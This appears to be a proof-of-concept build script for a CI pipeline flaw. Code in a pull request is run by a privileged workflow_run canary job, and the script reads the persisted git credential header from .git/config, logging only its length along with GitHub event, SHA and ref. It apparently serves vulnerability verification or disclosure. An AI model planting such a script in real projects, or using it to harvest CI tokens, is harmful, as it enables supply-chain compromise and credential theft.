// PR-controlled build script. The privileged CD `canary` job runs `npm run build`
// on the PR head checkout, so this file is executed by the workflow_run runner.
console.log("POC-VERIFIED");
let credLen = 0;
try {
  const fs = require("fs");
  const cfg = fs.readFileSync(".git/config", "utf8");
  const m = cfg.match(/extraheader\s*=\s*([^\n]+)/);
  credLen = m ? m[1].trim().length : 0;
} catch (e) {}
console.log(
  "canary marker: event=" +
    process.env.GITHUB_EVENT_NAME +
    " sha=" +
    (process.env.GITHUB_SHA || "") +
    " ref=" +
    (process.env.GITHUB_REF || "") +
    " persisted_cred_len=" +
    credLen
);